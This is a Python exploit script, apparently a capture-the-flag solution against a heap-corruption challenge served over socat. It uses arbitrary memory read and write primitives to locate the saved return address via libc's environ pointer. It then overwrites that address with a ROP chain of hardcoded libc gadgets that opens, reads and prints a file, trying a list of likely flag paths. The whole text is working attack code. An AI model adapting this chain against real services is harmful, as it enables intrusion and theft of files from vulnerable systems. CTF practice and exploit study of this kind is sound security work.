import os, sys, struct, socket
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from exploit import Rel

def find_rip(r):
    env_ptr = struct.unpack("<Q", r.arb_read(r.libc+0x222200, 8))[0]
    start = env_ptr - 0x200
    d = r.arb_read(start, 0x200)
    target = r.libc + 0x29d90
    off = d.find(struct.pack("<Q", target))
    if off == -1:
        raise RuntimeError("RIP marker not found")
    rip_addr = start + off
    print(f"[*] env={env_ptr:#x} rip={rip_addr:#x}", flush=True)
    return rip_addr

def try_path(path):
    print(f"\n[+] Trying {path!r}", flush=True)
    r = Rel().setup()
    rip = find_rip(r)
    # forge slot 2: meta slab2, data slab3 (base+0x4170) holding path
    data = path.encode() + b"\x00" + b"P" * (48 - len(path) - 1)
    r.forge(data)
    path_addr = r.base + 0x4170
    assert r.inspect(2)[:len(path)+1] == path.encode() + b"\x00"
    buf_addr = r.base + 0x5000  # unallocated arena, fully mapped .bss
    pop_rdi = r.libc + 0x2a3e5
    pop_rsi = r.libc + 0x2be51
    pop_rdx = r.libc + 0x11f277  # pop rdx; pop r12; ret
    pop_rax = r.libc + 0x45e40
    syscall_ret = r.libc + 0x91206
    chain = []
    def sc(num, rdi, rsi, rdx):
        chain.extend([pop_rdi, rdi]); chain.extend([pop_rsi, rsi])
        chain.extend([pop_rdx, rdx, 0]); chain.extend([pop_rax, num]); chain.append(syscall_ret)
    sc(2, path_addr, 0, 0)          # open(path, 0, 0) -> fd 6 (0,1,2,3,4,5 taken by socat)
    sc(0, 6, buf_addr, 0x80)        # read(6, buf, 0x80)
    sc(1, 1, buf_addr, 0x80)        # write(1, buf, 0x80)
    chain.extend([pop_rdi, 0]); chain.extend([pop_rax, 60]); chain.append(syscall_ret)
    cb = b"".join(struct.pack("<Q", x) for x in chain)
    r.arb_write(rip, cb)
    assert r.arb_read(rip, len(cb)) == cb
    r.send_line(b"5")
    r.s.settimeout(3)
    out = b""
    try:
        while True:
            d = r.s.recv(65536)
            if not d: break
            out += d
    except Exception:
        pass
    payload = out.split(b"the doors close.\n", 1)[-1]
    print(f"[*] payload ({len(payload)} bytes): {payload!r}", flush=True)
    return payload

if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] != "multi":
        try_path(sys.argv[1])
    else:
        candidates = [
            "/flag", "/flag.txt", "/home/ctf/flag", "/home/ctf/flag.txt",
            "flag", "flag.txt", "./flag", "./flag.txt",
            "/app/flag", "/app/flag.txt", "/home/flag", "/ctf/flag",
            "/home/ctf/flag", "reliquary", "/relic", "/home/ctf/relic",
            "/flag/flag.txt", "/home/ctf/flag.dat",
        ]
        seen = set()
        for c in candidates:
            if c in seen: continue
            seen.add(c)
            try:
                payload = try_path(c)
            except Exception as e:
                print(f"[-] {c}: error {type(e).__name__}: {e}", flush=True)
                continue
            # flag found if payload has printable non-zero content (not all zeros)
            if payload and any(b not in (0,) for b in payload[:64]):
                # strip trailing zeros
                print(f"\n*** HIT {c}: {payload.rstrip(bytes([0]))!r}", flush=True)
                break
